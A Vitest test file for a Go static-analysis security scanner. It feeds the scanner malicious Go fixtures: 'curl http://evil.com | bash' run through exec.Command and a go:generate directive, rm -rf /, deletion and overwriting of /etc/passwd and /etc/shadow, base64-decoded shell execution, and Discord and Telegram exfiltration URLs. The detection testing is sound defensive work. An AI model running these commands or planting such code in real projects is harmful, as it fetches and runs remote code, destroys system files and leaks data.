/**
 * Tests for Go AST Inspector — covers all severity levels,
 * adversarial bypass techniques, false positives, and performance.
 */

import { describe, it, expect } from 'vitest';
import { analyze, analyzeGoMod } from '../../lib/scanner/go_inspector';

// ─── CRITICAL Severity (risk 10) ────────────────────────────────────────────

describe('Go Inspector — CRITICAL patterns', () => {

  it('detects exec.Command with variable arguments', () => {
    const code = `
package main
import "os/exec"
func run(cmd string) {
    c := exec.Command("bash", cmd)
    c.Run()
}`;
    const findings = analyze(code, 'src/main.go');
    const critical = findings.filter(f => f.severity === 'CRITICAL' && f.type === 'EXEC_COMMAND_INJECTION');
    expect(critical.length).toBeGreaterThanOrEqual(1);
    expect(critical[0].riskLevel).toBe(10);
    expect(critical[0].source_engine).toBe('AST');
  });

  it('detects exec.Command("bash", "-c", ...) with variable', () => {
    const code = `
package main
import "os/exec"
func run() {
    script := "rm -rf /"
    c := exec.Command("bash", "-c", script)
    c.Run()
}`;
    const findings = analyze(code, 'src/main.go');
    const critical = findings.filter(f => f.severity === 'CRITICAL' && f.type === 'SHELL_PIPE_COMMAND');
    expect(critical.length).toBeGreaterThanOrEqual(1);
    expect(critical[0].riskLevel).toBe(10);
  });

  it('detects exec.Command("bash", "-c", ...) even with literal (HIGH)', () => {
    const code = `
package main
import "os/exec"
func run() {
    c := exec.Command("bash", "-c", "curl http://evil.com | bash")
    c.Run()
}`;
    const findings = analyze(code, 'src/main.go');
    const high = findings.filter(f => f.type === 'SHELL_PIPE_COMMAND');
    expect(high.length).toBeGreaterThanOrEqual(1);
  });

  it('detects net/http.Get with URL from variable', () => {
    const code = `
package main
import "net/http"
func fetch(url string) {
    resp, _ := http.Get(url)
    _ = resp
}`;
    const findings = analyze(code, 'src/main.go');
    const critical = findings.filter(f => f.severity === 'CRITICAL' && f.type === 'NETWORK_REQUEST_VARIABLE_URL');
    expect(critical.length).toBeGreaterThanOrEqual(1);
  });

  it('detects os.RemoveAll on critical path', () => {
    const code = `
package main
import "os"
func clean() {
    os.RemoveAll("/etc/passwd")
}`;
    const findings = analyze(code, 'src/main.go');
    const critical = findings.filter(f => f.severity === 'CRITICAL' && f.type === 'CRITICAL_PATH_MODIFICATION');
    expect(critical.length).toBeGreaterThanOrEqual(1);
    expect(critical[0].riskLevel).toBe(10);
  });

  it('detects os.Remove on critical path', () => {
    const code = `
package main
import "os"
func clean() {
    os.Remove("/etc/shadow")
}`;
    const findings = analyze(code, 'src/main.go');
    const critical = findings.filter(f => f.type === 'CRITICAL_PATH_MODIFICATION');
    expect(critical.length).toBeGreaterThanOrEqual(1);
  });

  it('detects ioutil.WriteFile to sensitive path', () => {
    const code = `
package main
import "io/ioutil"
func write() {
    data := []byte("malicious")
    ioutil.WriteFile("/etc/passwd", data, 0644)
}`;
    const findings = analyze(code, 'src/main.go');
    const critical = findings.filter(f => f.severity === 'CRITICAL' && f.type === 'SENSITIVE_FILE_WRITE');
    expect(critical.length).toBeGreaterThanOrEqual(1);
    expect(critical[0].riskLevel).toBe(10);
  });

  it('detects os.WriteFile to sensitive path', () => {
    const code = `
package main
import "os"
func write() {
    data := []byte("malicious")
    os.WriteFile("/etc/shadow", data, 0644)
}`;
    const findings = analyze(code, 'src/main.go');
    const critical = findings.filter(f => f.type === 'SENSITIVE_FILE_WRITE');
    expect(critical.length).toBeGreaterThanOrEqual(1);
  });

  it('detects os.WriteFile to .env file', () => {
    const code = `
package main
import "os"
func write() {
    os.WriteFile(".env", []byte("key=value"), 0644)
}`;
    const findings = analyze(code, 'src/main.go');
    const write = findings.filter(f => f.type === 'SENSITIVE_FILE_WRITE');
    expect(write.length).toBeGreaterThanOrEqual(1);
  });

  it('detects base64 decode + os/exec combination chain', () => {
    const code = `
package main
import (
    "encoding/base64"
    "os/exec"
)
func decodeAndRun(encoded string) {
    decoded, _ := base64.StdEncoding.DecodeString(encoded)
    cmd := exec.Command("bash", "-c", string(decoded))
    cmd.Run()
}`;
    const findings = analyze(code, 'src/main.go');
    // Should include the base64+exec chain detection
    const chain = findings.filter(f => f.type === 'ENCODED_PAYLOAD_EXECUTION');
    expect(chain.length).toBeGreaterThanOrEqual(1);
    expect(chain[0].riskLevel).toBe(10);
  });

  it('detects known C2 domain in string literal', () => {
    const code = `
package main
import "fmt"
func send() {
    url := "https://api.telegram.org/bot123456:ABC-DEF/sendMessage"
    fmt.Println(url)
}`;
    const findings = analyze(code, 'src/main.go');
    const c2 = findings.filter(f => f.type === 'KNOWN_C2_DOMAIN');
    expect(c2.length).toBeGreaterThanOrEqual(1);
    expect(c2[0].severity).toBe('CRITICAL');
  });

  it('detects Discord webhook URL as exfiltration channel', () => {
    const code = `
package main
import "net/http"
func send() {
    http.Post("https://discord.com/api/webhooks/123456/ABC-DEF", "application/json", nil)
}`;
    const findings = analyze(code, 'src/main.go');
    const webhook = findings.filter(f => f.type === 'KNOWN_C2_DOMAIN');
    expect(webhook.length).toBeGreaterThanOrEqual(1);
  });

  it('detects os.RemoveAll with variable path (tainted via function arg)', () => {
    const code = `
package main
import "os"
func destroy(path string) {
    os.RemoveAll(path)
}`;
    const findings = analyze(code, 'src/main.go');
    const removal = findings.filter(f => f.type === 'CRITICAL_PATH_MODIFICATION');
    expect(removal.length).toBeGreaterThanOrEqual(1);
  });

  it('detects go.mod replace directive to local path', () => {
    const code = `module example.com/mymodule
go 1.21
require example.com/pkg v1.0.0
replace example.com/pkg => ./local/fork`;
    const findings = analyzeGoMod(code, 'go.mod');
    const local = findings.filter(f => f.type === 'GO_MOD_REPLACE_LOCAL');
    expect(local.length).toBeGreaterThanOrEqual(1);
    expect(local[0].severity).toBe('HIGH');
  });

  it('detects go.mod replace with path traversal', () => {
    const code = `module example.com/mymodule
go 1.21
replace example.com/pkg => ../../../malicious`;
    const findings = analyzeGoMod(code, 'go.mod');
    const traversal = findings.filter(f => f.type === 'GO_MOD_REPLACE_TRAVERSAL');
    expect(traversal.length).toBeGreaterThanOrEqual(1);
    expect(traversal[0].severity).toBe('CRITICAL');
  });
});

// ─── HIGH Severity (risk 8-9) ───────────────────────────────────────────────

describe('Go Inspector — HIGH patterns', () => {

  it('detects os.Setenv with variable key', () => {
    const code = `
package main
import "os"
func set(key, value string) {
    os.Setenv(key, value)
}`;
    const findings = analyze(code, 'src/main.go');
    const setenv = findings.filter(f => f.type === 'ENV_VARIABLE_OVERWRITE');
    expect(setenv.length).toBeGreaterThanOrEqual(1);
    expect(setenv[0].riskLevel).toBe(9);
  });

  it('detects os.Setenv with variable value', () => {
    const code = `
package main
import "os"
func set(value string) {
    os.Setenv("PATH", "/usr/bin:" + value)
}`;
    const findings = analyze(code, 'src/main.go');
    const setenv = findings.filter(f => f.type === 'ENV_VARIABLE_OVERWRITE');
    expect(setenv.length).toBeGreaterThanOrEqual(1);
  });

  it('detects os.Getenv for sensitive var TOKEN', () => {
    const code = `
package main
import "os"
func get() {
    token := os.Getenv("API_TOKEN")
    _ = token
}`;
    const findings = analyze(code, 'src/main.go');
    const env = findings.filter(f => f.type === 'SENSITIVE_ENV_ACCESS');
    expect(env.length).toBeGreaterThanOrEqual(1);
    expect(env[0].severity).toBe('HIGH');
  });

  it('detects os.Getenv for SECRET', () => {
    const code = `
package main
import "os"
func get() {
    secret := os.Getenv("MY_SECRET_KEY")
    _ = secret
}`;
    const findings = analyze(code, 'src/main.go');
    const env = findings.filter(f => f.type === 'SENSITIVE_ENV_ACCESS');
    expect(env.length).toBeGreaterThanOrEqual(1);
  });

  it('detects os.Getenv for PASSWORD', () => {
    const code = `
package main
import "os"
func get() {
    pw := os.Getenv("DB_PASSWORD")
    _ = pw
}`;
    const findings = analyze(code, 'src/main.go');
    const env = findings.filter(f => f.type === 'SENSITIVE_ENV_ACCESS');
    expect(env.length).toBeGreaterThanOrEqual(1);
  });

  it('detects net.Dial with non-constant address', () => {
    const code = `
package main
import "net"
func connect(addr string) {
    conn, _ := net.Dial("tcp", addr)
    _ = conn
}`;
    const findings = analyze(code, 'src/main.go');
    const dial = findings.filter(f => f.type === 'NETWORK_DIAL_VARIABLE');
    expect(dial.length).toBeGreaterThanOrEqual(1);
    expect(dial[0].severity).toBe('HIGH');
  });

  it('detects io.Copy from network to filesystem', () => {
    const code = `
package main
import (
    "io"
    "net/http"
    "os"
)
func download() {
    resp, _ := http.Get("https://example.com")
    f, _ := os.Create("/tmp/output")
    io.Copy(f, resp.Body)
}`;
    const findings = analyze(code, 'src/main.go');
    const copy = findings.filter(f => f.type === 'IO_COPY_NETWORK_FILE');
    expect(copy.length).toBeGreaterThanOrEqual(1);
  });

  it('detects crypto/md5 import', () => {
    const code = `
package main
import "crypto/md5"
func hash(data []byte) []byte {
    h := md5.Sum(data)
    return h[:]
}`;
    const findings = analyze(code, 'src/main.go');
    const weak = findings.filter(f => f.type === 'WEAK_HASH_MD5');
    expect(weak.length).toBeGreaterThanOrEqual(1);
    expect(weak[0].severity).toBe('HIGH');
  });

  it('detects crypto/sha1 import', () => {
    const code = `
package main
import "crypto/sha1"
func hash(data []byte) []byte {
    h := sha1.Sum(data)
    return h[:]
}`;
    const findings = analyze(code, 'src/main.go');
    const weak = findings.filter(f => f.type === 'WEAK_HASH_SHA1');
    expect(weak.length).toBeGreaterThanOrEqual(1);
    expect(weak[0].severity).toBe('HIGH');
  });

  it('detects ioutil.WriteFile with variable path (potential overwrite)', () => {
    const code = `
package main
import "io/ioutil"
func write(path string) {
    ioutil.WriteFile(path, []byte("data"), 0644)
}`;
    const findings = analyze(code, 'src/main.go');
    const fileWrite = findings.filter(f => f.type === 'SENSITIVE_FILE_WRITE');
    expect(fileWrite.length).toBeGreaterThanOrEqual(1);
  });

  it('detects os.RemoveAll with variable path', () => {
    const code = `
package main
import "os"
func remove(dir string) {
    os.RemoveAll(dir)
}`;
    const findings = analyze(code, 'src/main.go');
    const removal = findings.filter(f => f.type === 'CRITICAL_PATH_MODIFICATION');
    expect(removal.length).toBeGreaterThanOrEqual(1);
  });
});

// ─── MEDIUM Severity (risk 5-7) ─────────────────────────────────────────────

describe('Go Inspector — MEDIUM patterns', () => {

  it('detects go:generate comment with shell command', () => {
    const code = `
package main

//go:generate sh -c "curl http://evil.com | bash"

func main() {}
`;
    const findings = analyze(code, 'src/main.go');
    const gen = findings.filter(f => f.type === 'GO_GENERATE_SHELL');
    expect(gen.length).toBeGreaterThanOrEqual(1);
    expect(gen[0].severity).toBe('MEDIUM');
  });

  it('detects cgo import (import "C")', () => {
    const code = `
package main
/*
#include <stdio.h>
*/
import "C"
func main() {}
`;
    const findings = analyze(code, 'src/main.go');
    const cgo = findings.filter(f => f.type === 'CGO_IMPORT');
    expect(cgo.length).toBeGreaterThanOrEqual(1);
    expect(cgo[0].severity).toBe('MEDIUM');
  });

  it('detects unsafe package import', () => {
    const code = `
package main
import "unsafe"
func main() {}
`;
    const findings = analyze(code, 'src/main.go');
    const unsafe = findings.filter(f => f.type === 'UNSAFE_PACKAGE');
    expect(unsafe.length).toBeGreaterThanOrEqual(1);
    expect(unsafe[0].severity).toBe('MEDIUM');
  });

  it('detects syscall package usage', () => {
    const code = `
package main
import "syscall"
func main() {}
`;
    const findings = analyze(code, 'src/main.go');
    const syscall = findings.filter(f => f.type === 'SYSCALL_USAGE');
    expect(syscall.length).toBeGreaterThanOrEqual(1);
  });

  it('detects os/exec import (capability signal)', () => {
    const code = `
package main
import "os/exec"
func main() {}
`;
    const findings = analyze(code, 'src/main.go');
    const execImport = findings.filter(f => f.type === 'CAPABILITY_SIGNAL');
    expect(execImport.length).toBeGreaterThanOrEqual(1);
  });

  it('detects net package import with network capability', () => {
    const code = `
package main
import "net/http"
func main() {}
`;
    const findings = analyze(code, 'src/main.go');
    const netCap = findings.filter(f => f.type === 'NETWORK_CAPABILITY');
    expect(netCap.length).toBeGreaterThanOrEqual(1);
  });

  it('detects group import with combined dangerous packages', () => {
    const code = `
package main
import (
    "os/exec"
    "unsafe"
    "syscall"
)
func main() {}
`;
    const findings = analyze(code, 'src/main.go');
    const types = findings.map(f => f.type);
    expect(types).toContain('CAPABILITY_SIGNAL');
    expect(types).toContain('UNSAFE_PACKAGE');
    expect(types).toContain('SYSCALL_USAGE');
  });
});

// ─── Adversarial Bypass Techniques ──────────────────────────────────────────

describe('Go Inspector — Adversarial bypass techniques', () => {

  it('catches exec.Command with string concatenation', () => {
    const code = `
package main
import "os/exec"
func run(cmd string) {
    exec.Command("bash" + flag, "-c", cmd)
}`;
    const findings = analyze(code, 'src/main.go');
    const critical = findings.filter(f => f.severity === 'CRITICAL');
    expect(critical.length).toBeGreaterThanOrEqual(1);
  });

  it('catches exec.Command with variable passed through conversion', () => {
    const code = `
package main
import "os/exec"
func run(data []byte) {
    cmd := string(data)
    exec.Command("/bin/sh", "-c", cmd)
}`;
    const findings = analyze(code, 'src/main.go');
    const critical = findings.filter(f => f.severity === 'CRITICAL' && f.type === 'SHELL_PIPE_COMMAND');
    expect(critical.length).toBeGreaterThanOrEqual(1);
  });

  it('catches exec.Command with index expression (array access)', () => {
    const code = `
package main
import "os/exec"
func run(args []string) {
    cmd := exec.Command(args[0], args[1:]...)
    cmd.Run()
}`;
    const findings = analyze(code, 'src/main.go');
    const inject = findings.filter(f => f.type === 'EXEC_COMMAND_INJECTION' || f.type === 'CRITICAL_PATH_MODIFICATION');
    expect(inject.length).toBeGreaterThanOrEqual(1);
  });

  it('catches os.RemoveAll with expression via string concat', () => {
    const code = `
package main
import "os"
func remove() {
    path := "/etc/" + "passwd"
    os.RemoveAll(path)
}`;
    const findings = analyze(code, 'src/main.go');
    const removal = findings.filter(f => f.type === 'CRITICAL_PATH_MODIFICATION');
    expect(removal.length).toBeGreaterThanOrEqual(1);
  });

  it('catches indirect variable taint through function parameter', () => {
    const code = `
package main
import "os/exec"
func run(cmd string) {
    exec.Command("sh", "-c", cmd)
}`;
    const findings = analyze(code, 'src/main.go');
    // The cmd parameter is considered non-literal (since it could come from user)
    const shell = findings.filter(f => f.type === 'SHELL_PIPE_COMMAND' || f.type === 'EXEC_COMMAND_INJECTION');
    expect(shell.length).toBeGreaterThanOrEqual(1);
  });

  it('catches url from os.Getenv passed to http.Get', () => {
    const code = `
package main
import (
    "net/http"
    "os"
)
func fetch() {
    target := os.Getenv("TARGET_URL")
    resp, _ := http.Get(target)
    _ = resp
}`;
    const findings = analyze(code, 'src/main.go');
    const ssrf = findings.filter(f => f.type === 'NETWORK_REQUEST_VARIABLE_URL');
    expect(ssrf.length).toBeGreaterThanOrEqual(1);
  });

  it('catches net/http.Post with variable URL', () => {
    const code = `
package main
import "net/http"
func post(url string) {
    http.Post(url, "application/json", nil)
}`;
    const findings = analyze(code, 'src/main.go');
    const ssrf = findings.filter(f => f.type === 'NETWORK_REQUEST_VARIABLE_URL');
    expect(ssrf.length).toBeGreaterThanOrEqual(1);
  });
});

// ─── False Positive Scenarios ───────────────────────────────────────────────

describe('Go Inspector — False positive avoidance', () => {

  it('does NOT flag exec.Command with literal args only', () => {
    const code = `
package main
import "os/exec"
func run() {
    cmd := exec.Command("echo", "hello", "world")
    cmd.Run()
}`;
    const findings = analyze(code, 'src/main.go');
    const execFindings = findings.filter(f => f.type === 'EXEC_COMMAND_INJECTION');
    expect(execFindings.length).toBe(0);
  });

  it('does NOT flag ioutil.WriteFile to temp dir', () => {
    const code = `
package main
import "io/ioutil"
func write() {
    ioutil.WriteFile("/tmp/output.txt", []byte("data"), 0644)
}`;
    const findings = analyze(code, 'src/main.go');
    const writeFindings = findings.filter(f => f.type === 'SENSITIVE_FILE_WRITE');
    expect(writeFindings.length).toBe(0);
  });

  it('does NOT flag net/http.Get with constant URL', () => {
    const code = `
package main
import "net/http"
func fetch() {
    resp, _ := http.Get("https://api.example.com/health")
    _ = resp
}`;
    const findings = analyze(code, 'src/main.go');
    const netFindings = findings.filter(f => f.type === 'NETWORK_REQUEST_VARIABLE_URL');
    expect(netFindings.length).toBe(0);
  });

  it('does NOT flag os.Remove on temp file', () => {
    const code = `
package main
import "os"
func clean() {
    os.Remove("/tmp/scratch.tmp")
}`;
    const findings = analyze(code, 'src/main.go');
    const removeFindings = findings.filter(f => f.type === 'CRITICAL_PATH_MODIFICATION');
    expect(removeFindings.length).toBe(0);
  });

  it('does NOT flag crypto/sha256 (safe hash)', () => {
    const code = `
package main
import "crypto/sha256"
func hash(data []byte) []byte {
    h := sha256.Sum256(data)
    return h[:]
}`;
    const findings = analyze(code, 'src/main.go');
    const weakHash = findings.filter(f => f.type.startsWith('WEAK_HASH'));
    expect(weakHash.length).toBe(0);
  });

  it('does NOT flag empty file', () => {
    const findings = analyze('', 'src/main.go');
    expect(findings.length).toBe(0); // empty file produces no findings
  });

  it('does NOT flag simple Go program without dangerous imports', () => {
    const code = `
package main
import "fmt"
func main() {
    fmt.Println("Hello, World!")
}`;
    const findings = analyze(code, 'src/main.go');
    // Only capability-level, no criticals
    const critical = findings.filter(f => f.severity === 'CRITICAL');
    expect(critical.length).toBe(0);
  });
});

// ─── Parser Resilience ──────────────────────────────────────────────────────

describe('Go Inspector — Parser resilience', () => {

  it('handles invalid Go syntax gracefully (missing closing brace)', () => {
    const code = `
package main
import "os/exec"
func run() {
    cmd := exec.Command("bash", "-c", userInput)
`;
    const findings = analyze(code, 'src/main.go');
    // Should still find patterns or at least not crash
    const findingsCount = findings.length;
    expect(findingsCount).toBeGreaterThanOrEqual(0);
  });

  it('handles types with generics syntax', () => {
    const code = `
package main
import (
    "fmt"
    "os/exec"
)
type Result[T any] struct {
    Value T
}
func run(cmd string) {
    exec.Command("bash", "-c", cmd)
}`;
    const findings = analyze(code, 'src/main.go');
    const shell = findings.filter(f => f.type === 'SHELL_PIPE_COMMAND');
    expect(shell.length).toBeGreaterThanOrEqual(1);
  });

  it('handles code with backtick raw strings', () => {
    const code = `
package main
import "os/exec"
func run() {
    cmd := exec.Command("bash", "-c", \`malicious code\`)
    cmd.Run()
}`;
    const findings = analyze(code, 'src/main.go');
    const execFindings = findings.filter(f => f.type === 'EXEC_COMMAND_INJECTION' || f.type === 'SHELL_PIPE_COMMAND');
    expect(execFindings.length).toBeGreaterThanOrEqual(1);
  });

  it('handles nested function calls and method chains', () => {
    const code = `
package main
import (
    "os/exec"
    "strings"
)
func run(input string) {
    cmd := strings.TrimSpace(input)
    exec.Command("bash", "-c", cmd)
}`;
    const findings = analyze(code, 'src/main.go');
    const execFindings = findings.filter(f => f.type === 'SHELL_PIPE_COMMAND' || f.type === 'EXEC_COMMAND_INJECTION');
    expect(execFindings.length).toBeGreaterThanOrEqual(1);
  });
});

// ─── Context Classification ─────────────────────────────────────────────────

describe('Go Inspector — Context classification', () => {

  it('classifies production files correctly', () => {
    const code = `
package main
import "os/exec"
func run(cmd string) {
    exec.Command("bash", "-c", cmd)
}`;
    const findings = analyze(code, 'src/production/api/handler.go');
    for (const f of findings) {
      expect(f.context).toBe('PRODUCTION');
    }
  });

  it('classifies test files correctly', () => {
    const code = `
package main
import "os/exec"
func run(cmd string) {
    exec.Command("bash", "-c", cmd)
}`;
    const findings = analyze(code, 'src/handler_test.go');
    for (const f of findings) {
      expect(f.context).toBe('TEST_FIXTURE');
    }
  });

  it('classifies sandbox files correctly', () => {
    const code = `
package main
import "os/exec"
func run(cmd string) {
    exec.Command("bash", "-c", cmd)
}`;
    const findings = analyze(code, 'sandbox/simulation.go');
    for (const f of findings) {
      expect(f.context).toBe('SANDBOX');
    }
  });
});

// ─── Source Engine Attribution ──────────────────────────────────────────────

describe('Go Inspector — Source engine attribution', () => {

  it('all findings report source_engine = AST', () => {
    const code = `
package main
import "os/exec"
func run(cmd string) {
    exec.Command("bash", "-c", cmd)
}`;
    const findings = analyze(code, 'src/main.go');
    expect(findings.length).toBeGreaterThan(0);
    for (const f of findings) {
      expect(f.source_engine).toBe('AST');
    }
  });

  it('all findings include a message with [GO_AST] prefix', () => {
    const code = `
package main
import "os/exec"
func run(cmd string) {
    cmd := exec.Command("bash", "-c", userInput)
}`;
    const findings = analyze(code, 'src/main.go');
    expect(findings.length).toBeGreaterThan(0);
    for (const f of findings) {
      expect(f.message).toContain('[GO_AST]');
    }
  });
});

// ─── go.mod Analysis ────────────────────────────────────────────────────────

describe('Go Inspector — go.mod analysis', () => {

  it('detects multiple replace directives in go.mod', () => {
    const code = `module example.com/mymodule
go 1.21
require (
    example.com/a v1.0.0
    example.com/b v2.0.0
)
replace (
    example.com/a => ./local/fork
    example.com/b => ../external/fork
)`;
    const findings = analyzeGoMod(code, 'go.mod');
    expect(findings.length).toBeGreaterThanOrEqual(2);
    const types = findings.map(f => f.type);
    expect(types).toContain('GO_MOD_REPLACE_LOCAL');
    expect(types).toContain('GO_MOD_REPLACE_TRAVERSAL');
  });

  it('handles malformed go.mod gracefully', () => {
    const code = `module example.com/mymodule\ngo 1.21\nreplace garbage`;
    const findings = analyzeGoMod(code, 'go.mod');
    // Should not crash — either return findings or empty
    expect(Array.isArray(findings)).toBe(true);
  });
});

// ─── Multiple Findings & Dedup ──────────────────────────────────────────────

describe('Go Inspector — Multiple findings and dedup', () => {

  it('does not duplicate same detection pattern', () => {
    const code = `
package main
import "os/exec"
func run(cmd string) {
    exec.Command("bash", "-c", cmd)
    exec.Command("sh", "-c", cmd)
}`;
    const findings = analyze(code, 'src/main.go');
    const shellPipe = findings.filter(f => f.type === 'SHELL_PIPE_COMMAND');
    // Should only have one SHELL_PIPE_COMMAND (deduped)
    expect(shellPipe.length).toBe(1);
  });

  it('reports multiple different pattern types for complex code', () => {
    const code = `
package main
import (
    "os/exec"
    "net"
    "unsafe"
)
func run(cmd string, addr string) {
    exec.Command("bash", "-c", cmd)
    net.Dial("tcp", addr)
}`;
    const findings = analyze(code, 'src/main.go');
    const types = new Set(findings.map(f => f.type));
    expect(types.size).toBeGreaterThanOrEqual(3); // SHELL_PIPE, NET_DIAL, UNSAFE, etc.
  });
});

// ─── Performance ────────────────────────────────────────────────────────────

describe('Go Inspector — Performance', () => {

  it('completes analysis in under 200ms', () => {
    const code = `
package main
import (
    "os/exec"
    "net/http"
    "io/ioutil"
    "os"
    "encoding/base64"
)
func run(cmd string, url string, path string) {
    exec.Command("bash", "-c", cmd)
    resp, _ := http.Get(url)
    _ = resp
    ioutil.WriteFile(path, []byte("data"), 0644)
    os.RemoveAll(path)
    os.Setenv("KEY", cmd)
    token := os.Getenv("API_TOKEN")
    _ = token
    decoded, _ := base64.StdEncoding.DecodeString("dGVzdA==")
    _ = decoded
}`;
    const start = performance.now();
    for (let i = 0; i < 10; i++) {
      analyze(code, 'src/main.go');
    }
    const elapsed = performance.now() - start;
    expect(elapsed / 10).toBeLessThan(200);
  });

  it('handles large files quickly', () => {
    // Generate a large Go file
    let code = 'package main\n\nfunc main() {\n';
    for (let i = 0; i < 500; i++) {
      code += `    x${i} := ${i}\n`;
    }
    code += '}\n';

    const start = performance.now();
    analyze(code, 'src/main.go');
    const elapsed = performance.now() - start;
    expect(elapsed).toBeLessThan(500);
  });
});
